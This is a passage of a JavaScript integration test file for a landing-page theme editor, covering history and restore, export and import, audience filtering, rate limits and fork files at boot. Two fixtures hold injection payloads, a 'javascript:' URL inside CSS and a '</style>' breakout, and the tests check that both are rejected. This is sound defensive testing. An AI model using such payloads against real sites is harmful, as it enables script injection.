    assert.ok(entry, JSON.stringify(audit.json.entries.slice(0, 2)));
    assert.equal(entry.sessionUser, 'dana');
    assert.equal(audit.json.verify.ok, true);
  });

  test('history, restore, discard, export / import and reset to the fork default', async () => {
    const hist = await h.api('GET', '/api/landing/history', { jar: designer });
    assert.ok(hist.json.history.length >= 2);
    assert.equal(hist.json.history[0].version, 2);
    const one = await h.api('GET', '/api/landing/history/1', { jar: designer });
    assert.equal(one.json.theme.landing.sections[0].props.heading, 'Draft hello');
    const restored = await h.api('POST', '/api/landing/history/1/restore', { jar: designer, body: {} });
    assert.equal(restored.status, 200);
    assert.equal(restored.json.meta.hasDraft, true);
    assert.equal(restored.json.draft.landing.sections[0].props.heading, 'Draft hello');
    const discard = await h.api('POST', '/api/landing/discard', { jar: designer, body: {} });
    assert.equal(discard.json.meta.hasDraft, false);
    assert.equal(discard.json.draft.landing.sections[0].type, 'rich_text');

    const exp = await h.api('GET', '/api/landing/export?name=Mine', { headers: bearer(readKey) });
    assert.equal(exp.status, 200);
    assert.match(exp.res.headers.get('content-disposition'), /attachment/);
    assert.equal(exp.json.format, 'zk-voting-theme');
    const evil = structuredClone(exp.json);
    evil.theme.css = 'a{background:url(javascript:alert(1))}';
    const refused = await h.api('POST', '/api/landing/import', { jar: designer, body: evil });
    assert.equal(refused.status, 400);
    const imp = await h.api('POST', '/api/landing/import', { jar: designer, body: exp.json });
    assert.equal(imp.status, 200, imp.json?.error);
    assert.equal(imp.json.meta.hasDraft, true);
    assert.deepEqual(imp.json.draft, exp.json.theme);

    const reset = await h.api('POST', '/api/landing/reset', { jar: designer, body: {} });
    assert.equal(reset.status, 200);
    assert.equal(reset.json.meta.source, 'builtin');
    const live = await h.api('GET', '/api/landing');
    assert.deepEqual(live.json.landing.sections.map((s) => s.id), defaultSections().map((s) => s.id));
    const actions = (await h.api('GET', '/api/site-admin/audit?area=landing', { jar: admin })).json.entries.map((e) => e.reason);
    for (const a of ['landing.publish', 'landing.reset', 'landing.import', 'landing.restore', 'landing.discard_draft', 'landing.draft_save']) {
      assert.ok(actions.includes(a), a);
    }
  });

  test('audience is filtered on the server', async () => {
    const put = await h.api('PUT', '/api/landing/draft', {
      jar: designer,
      body: { landing: { sections: [{ id: 'staff', type: 'rich_text', audience: 'admin', props: { markdown: 'staff only' } }, { id: 'all', type: 'rich_text', props: { markdown: 'everyone' } }] } },
    });
    assert.equal(put.status, 200);
    await h.api('POST', '/api/landing/publish', { jar: designer, body: {} });
    assert.deepEqual((await h.api('GET', '/api/landing')).json.landing.sections.map((s) => s.id), ['all']);
    assert.deepEqual((await h.api('GET', '/api/landing', { jar: admin })).json.landing.sections.map((s) => s.id), ['staff', 'all']);
    await h.api('POST', '/api/landing/reset', { jar: designer, body: {} });
  });

  test('writes are rate limited', async () => {
    let last;
    for (let i = 0; i < 65; i += 1) {
      last = await h.api('POST', '/api/landing/discard', { headers: bearer(officerKey), body: {} });
      if (last.status === 429) break;
    }
    assert.equal(last.status, 429);
    assert.equal(last.json.code, 'RATE_LIMITED');
  });
});

describe('fork files at boot', () => {
  const h = harness();
  before(() =>
    h.start(async (tmp) => {
      await writeFile(path.join(tmp, 'landing.json'), JSON.stringify({ sections: [{ id: 'fork', type: 'hero', props: { heading: 'Fork default' } }] }));
      await writeFile(path.join(tmp, 'custom.css'), '</style>');
      await writeFile(path.join(tmp, 'footer.html'), '<p>Fork footer</p>');
      return {};
    }),
  );
  after(() => h.stop());

  test('fork files are the default, a bad file falls back, the UI overrides, reset returns to the files', async () => {
    const live = await h.api('GET', '/api/landing');
    assert.equal(live.json.landing.sections[0].props.heading, 'Fork default');
    assert.equal(live.json.footerHtml, '<p>Fork footer</p>');
    assert.equal(live.json.cssUrl, null);
    const admin = await h.login('admin');
    const draft = await h.api('GET', '/api/landing/draft', { jar: admin });
    assert.equal(draft.json.meta.source, 'fork-files');
    assert.equal(draft.json.fork.sources.css, 'builtin');
    assert.equal(draft.json.fork.errors[0].part, 'css');
    await h.api('PUT', '/api/landing/draft', { jar: admin, body: { landing: { sections: [{ id: 'ui', type: 'hero', props: { heading: 'From the UI' } }] } } });
    await h.api('POST', '/api/landing/publish', { jar: admin, body: {} });
    assert.equal((await h.api('GET', '/api/landing')).json.landing.sections[0].props.heading, 'From the UI');
    await h.api('POST', '/api/landing/reset', { jar: admin, body: {} });
    assert.equal((await h.api('GET', '/api/landing')).json.landing.sections[0].props.heading, 'Fork default');
  });
});
